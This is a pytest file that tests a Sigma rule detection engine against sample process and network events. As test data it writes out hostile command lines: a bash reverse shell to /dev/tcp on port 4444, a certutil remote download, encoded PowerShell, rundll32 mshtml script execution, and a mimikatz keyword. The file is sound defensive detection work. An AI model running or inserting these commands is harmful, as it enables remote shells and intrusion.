from pathlib import Path

import pytest

from libs.detection.sigma_engine import SigmaEngine
from libs.schemas.events import RawEvent

ROOT = Path(__file__).resolve().parents[2]


def engine_with(rule_yaml: str) -> SigmaEngine:
    eng = SigmaEngine(str(ROOT / "nao-existe"))
    assert eng.load(rule_yaml) == 1
    return eng


def ev(**kw) -> RawEvent:
    data = kw.pop("data", {})
    return RawEvent(agent_id="a", event_type=kw.pop("event_type", "process"), data=data, **kw)


RULE = """
title: Teste
logsource: {category: process_creation, product: windows}
detection:
  sel_img:
    Image|endswith: '\\\\rundll32.exe'
  sel_cli:
    CommandLine|contains|all: ['javascript:', 'RunHTMLApplication']
  sel_re:
    CommandLine|re: '(?i)mshtml,\\s*RunHTML'
  filter:
    User: 'NT AUTHORITY\\SYSTEM'
  condition: sel_img and 1 of sel_c* and not filter
level: critical
"""


def test_all_modifier_and_not_filter():
    eng = engine_with(RULE)
    hit = ev(command_line="rundll32 javascript:..\\mshtml,RunHTMLApplication", data={"exe": r"C:\W\rundll32.exe"})
    assert [m.score for m in eng.evaluate(hit)] == [90]
    only_one = ev(command_line="rundll32 javascript:x", data={"exe": r"C:\W\rundll32.exe"})
    assert eng.evaluate(only_one) == []
    filtered = ev(
        command_line="javascript: RunHTMLApplication",
        data={"exe": r"C:\W\rundll32.exe", "user": r"NT AUTHORITY\SYSTEM"},
    )
    assert eng.evaluate(filtered) == []


def test_wildcards_are_case_insensitive():
    eng = engine_with("""
title: Curinga
logsource: {category: process_creation}
detection:
  sel:
    CommandLine: '*whoami*/PRIV?'
  condition: sel
""")
    assert eng.evaluate(ev(command_line="cmd /c WHOAMI /privs"))
    assert not eng.evaluate(ev(command_line="cmd /c whoami /groups"))


def test_os_filter_uses_logsource_product():
    eng = engine_with(RULE)
    linux = ev(command_line="javascript: RunHTMLApplication", data={"exe": r"C:\W\rundll32.exe", "os": "linux"})
    assert eng.evaluate(linux) == []


def test_cidr_numbers_and_exists():
    eng = engine_with("""
title: Rede
logsource: {category: network_connection}
detection:
  sel:
    DestinationPort|gte: 1024
    DestinationIp|cidr: '203.0.113.0/24'
    Image|exists: true
  condition: sel
""")
    good = ev(event_type="network", remote_ip="203.0.113.5", data={"remote_port": 4444, "exe": "/bin/nc"})
    assert eng.evaluate(good)
    assert not eng.evaluate(ev(event_type="network", remote_ip="203.0.113.5", data={"remote_port": 4444}))
    assert not eng.evaluate(ev(event_type="network", remote_ip="198.51.100.5", data={"remote_port": 4444, "exe": "x"}))
    assert not eng.evaluate(ev(event_type="network", remote_ip="203.0.113.5", data={"remote_port": 80, "exe": "x"}))


def test_keyword_search():
    eng = engine_with("""
title: Palavra
logsource: {product: linux}
detection:
  keywords:
    - '*mimikatz*'
  condition: keywords
""")
    assert eng.evaluate(ev(command_line="./MIMIKATZ.exe"))
    assert not eng.evaluate(ev(command_line="ls"))


def test_invalid_rule_is_skipped():
    eng = SigmaEngine(str(ROOT / "nao-existe"))
    assert eng.load("title: sem detection\nlogsource: {product: x}\n") == 0
    assert eng.rules == []


@pytest.mark.parametrize("path", sorted((ROOT / "rules/sigma").rglob("*.yml")))
def test_bundled_rules_load(path):
    assert SigmaEngine(str(ROOT / "nao-existe")).load(path.read_text(), str(path)) == 1


def test_bundled_rules_detect_samples():
    eng = SigmaEngine(str(ROOT / "rules/sigma"))
    cases = {
        "Certutil usado para baixar arquivo": ev(
            command_line="certutil -urlcache -f http://x/a.exe a.exe", data={"exe": r"C:\W\certutil.exe"}
        ),
        "Reverse shell via /dev/tcp": ev(command_line="bash -i >& /dev/tcp/203.0.113.1/4444 0>&1"),
        "PowerShell com comando codificado": ev(
            command_line="powershell /enc SQBFAFgA", data={"exe": r"C:\W\powershell.exe"}
        ),
    }
    for title, event in cases.items():
        assert title in [m.rule for m in eng.evaluate(event)], title
